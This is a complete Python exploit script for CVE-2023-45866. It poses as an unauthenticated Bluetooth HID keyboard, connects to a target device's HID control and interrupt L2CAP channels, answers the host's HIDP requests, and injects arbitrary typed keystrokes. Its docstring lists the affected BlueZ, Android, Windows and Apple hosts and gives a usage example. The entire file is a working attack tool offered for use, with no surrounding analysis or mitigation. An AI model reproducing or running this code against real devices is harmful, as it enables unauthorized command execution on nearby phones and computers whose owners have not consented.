#!/usr/bin/env python3
"""CVE-2023-45866 - unauthenticated Bluetooth HID keyboard injection.

Connect to the HID Control (PSM 0x11) and Interrupt (PSM 0x13) L2CAP channels of
a Bluetooth HID host that accepts unauthenticated connections (BlueZ < 5.71 with
ClassicBondedOnly=false, Android 11-14, Windows, macOS/iOS), answer the HIDP
control requests, then send boot-keyboard reports. Run as root on Linux /
NetHunter / Kali chroot:

    python3 hid_inject.py --target AA:BB:CC:DD:EE:FF --text "id"
"""
import argparse
import socket
import sys
import threading
import time

PSM_CONTROL = 0x11
PSM_INTERRUPT = 0x13
SHIFT = 0x02

# HIDP transaction types (high nibble of the first byte)
T_HANDSHAKE = 0x0
T_HID_CONTROL = 0x1
T_GET_REPORT = 0x4
T_SET_REPORT = 0x5
T_GET_PROTOCOL = 0x6
T_SET_PROTOCOL = 0x7
T_DATA = 0xA

HS_SUCCESS = 0x00
HS_ERR_UNSUPPORTED = 0x03

# HID report descriptor: boot keyboard, 8-byte input report (modifier, reserved, 6 keys)
REPORT_DESC = bytes([
    0x05, 0x01, 0x09, 0x06, 0xA1, 0x01, 0x05, 0x07, 0x19, 0xE0, 0x29, 0xE7,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x08, 0x81, 0x02, 0x95, 0x01,
    0x75, 0x08, 0x81, 0x01, 0x95, 0x05, 0x75, 0x01, 0x05, 0x08, 0x19, 0x01,
    0x29, 0x05, 0x91, 0x02, 0x95, 0x01, 0x75, 0x03, 0x91, 0x01, 0x95, 0x06,
    0x75, 0x08, 0x15, 0x00, 0x25, 0x65, 0x05, 0x07, 0x19, 0x00, 0x29, 0x65,
    0x81, 0x00, 0xC0,
])

# US layout: char -> (modifier, HID keycode)
KEY = {
    'a': (0, 0x04), 'b': (0, 0x05), 'c': (0, 0x06), 'd': (0, 0x07), 'e': (0, 0x08),
    'f': (0, 0x09), 'g': (0, 0x0a), 'h': (0, 0x0b), 'i': (0, 0x0c), 'j': (0, 0x0d),
    'k': (0, 0x0e), 'l': (0, 0x0f), 'm': (0, 0x10), 'n': (0, 0x11), 'o': (0, 0x12),
    'p': (0, 0x13), 'q': (0, 0x14), 'r': (0, 0x15), 's': (0, 0x16), 't': (0, 0x17),
    'u': (0, 0x18), 'v': (0, 0x19), 'w': (0, 0x1a), 'x': (0, 0x1b), 'y': (0, 0x1c),
    'z': (0, 0x1d),
    '1': (0, 0x1e), '2': (0, 0x1f), '3': (0, 0x20), '4': (0, 0x21), '5': (0, 0x22),
    '6': (0, 0x23), '7': (0, 0x24), '8': (0, 0x25), '9': (0, 0x26), '0': (0, 0x27),
    ' ': (0, 0x2c), '\n': (0, 0x28), '\t': (0, 0x2b),
    '-': (0, 0x2d), '_': (SHIFT, 0x2d), '=': (0, 0x2e), '+': (SHIFT, 0x2e),
    '[': (0, 0x2f), '{': (SHIFT, 0x2f), ']': (0, 0x30), '}': (SHIFT, 0x30),
    '\\': (0, 0x31), '|': (SHIFT, 0x31), ';': (0, 0x33), ':': (SHIFT, 0x33),
    "'": (0, 0x34), '"': (SHIFT, 0x34), '`': (0, 0x35), '~': (SHIFT, 0x35),
    ',': (0, 0x36), '<': (SHIFT, 0x36), '.': (0, 0x37), '>': (SHIFT, 0x37),
    '/': (0, 0x38), '?': (SHIFT, 0x38),
    '!': (SHIFT, 0x1e), '@': (SHIFT, 0x1f), '#': (SHIFT, 0x20), '$': (SHIFT, 0x21),
    '%': (SHIFT, 0x22), '^': (SHIFT, 0x23), '&': (SHIFT, 0x24), '*': (SHIFT, 0x25),
    '(': (SHIFT, 0x26), ')': (SHIFT, 0x27),
}


def connect(addr, psm):
    """Open an L2CAP (SEQPACKET) connection to addr:psm."""
    s = socket.socket(socket.AF_BLUETOOTH, socket.SOCK_SEQPACKET, socket.BTPROTO_L2CAP)
    s.settimeout(8)
    s.connect((addr, psm))
    s.settimeout(0.5)
    return s


def data_frame(report_type, payload):
    """HIDP DATA transaction: header (type 0xA + report type), 2-byte LE length, payload."""
    return bytes([(T_DATA << 4) | (report_type & 0x03)]) + \
        len(payload).to_bytes(2, 'little') + payload


def control_loop(ctrl, stop, log):
    """Answer HIDP requests from the host on the control channel (boot keyboard device side)."""
    while not stop.is_set():
        try:
            pkt = ctrl.recv(64)
        except socket.timeout:
            continue
        except OSError as e:
            log("control channel closed: %s" % e)
            break
        if not pkt:
            break
        ttype = (pkt[0] >> 4) & 0x0F
        param = pkt[0] & 0x0F
        try:
            if ttype == T_GET_REPORT:
                # param = report type: 0 Other (report descriptor), 1 Input, 2 Output, 3 Feature
                payload = REPORT_DESC if param == 0 else bytes(8)
                ctrl.send(data_frame(0, payload))
            elif ttype == T_GET_PROTOCOL:
                # 0 = boot protocol (8-byte keyboard reports)
                ctrl.send(data_frame(0, bytes([0x00])))
            elif ttype in (T_SET_REPORT, T_SET_PROTOCOL, T_HID_CONTROL):
                ctrl.send(bytes([(T_HANDSHAKE << 4) | HS_SUCCESS]))
            elif ttype == T_HANDSHAKE:
                if param != HS_SUCCESS:
                    log("host handshake error 0x%02x" % param)
            elif ttype == T_DATA:
                pass
            else:
                ctrl.send(bytes([(T_HANDSHAKE << 4) | HS_ERR_UNSUPPORTED]))
        except OSError as e:
            log("control reply failed: %s" % e)
            break


def main():
    ap = argparse.ArgumentParser(description="CVE-2023-45866 HID keystroke injection")
    ap.add_argument("--target", "-t", required=True, help="target Bluetooth MAC")
    ap.add_argument("--text", "-x", default="id\n", help="text to type")
    ap.add_argument("--delay", type=float, default=0.04, help="delay between keys")
    a = ap.parse_args()

    def log(msg):
        print(msg, flush=True)

    try:
        ctrl = connect(a.target, PSM_CONTROL)
        log("[+] HID control channel connected (PSM 0x11)")
    except OSError as e:
        log("[-] no HID control channel (PSM 0x11): %s" % e)
        return 1
    try:
        intr = connect(a.target, PSM_INTERRUPT)
        log("[+] HID interrupt channel connected (PSM 0x13)")
    except OSError as e:
        log("[-] no HID interrupt channel (PSM 0x13): %s" % e)
        ctrl.close()
        return 1

    stop = threading.Event()
    responder = threading.Thread(target=control_loop, args=(ctrl, stop, log), daemon=True)
    responder.start()
    time.sleep(0.5)

    sent = 0
    try:
        for ch in a.text:
            if ch in KEY:
                m, k = KEY[ch]
            elif ch.isupper() and ch.lower() in KEY:
                m, k = KEY[ch.lower()]
                m |= SHIFT
            else:
                continue
            intr.send(bytes([m, 0, k, 0, 0, 0, 0, 0]))
            time.sleep(a.delay)
            intr.send(bytes(8))
            time.sleep(a.delay)
            sent += 1
    except OSError as e:
        log("[-] send failed after %d keys: %s" % (sent, e))
        stop.set()
        intr.close()
        ctrl.close()
        return 2

    log("[+] sent %d key strokes to %s" % (sent, a.target))
    stop.set()
    intr.close()
    ctrl.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
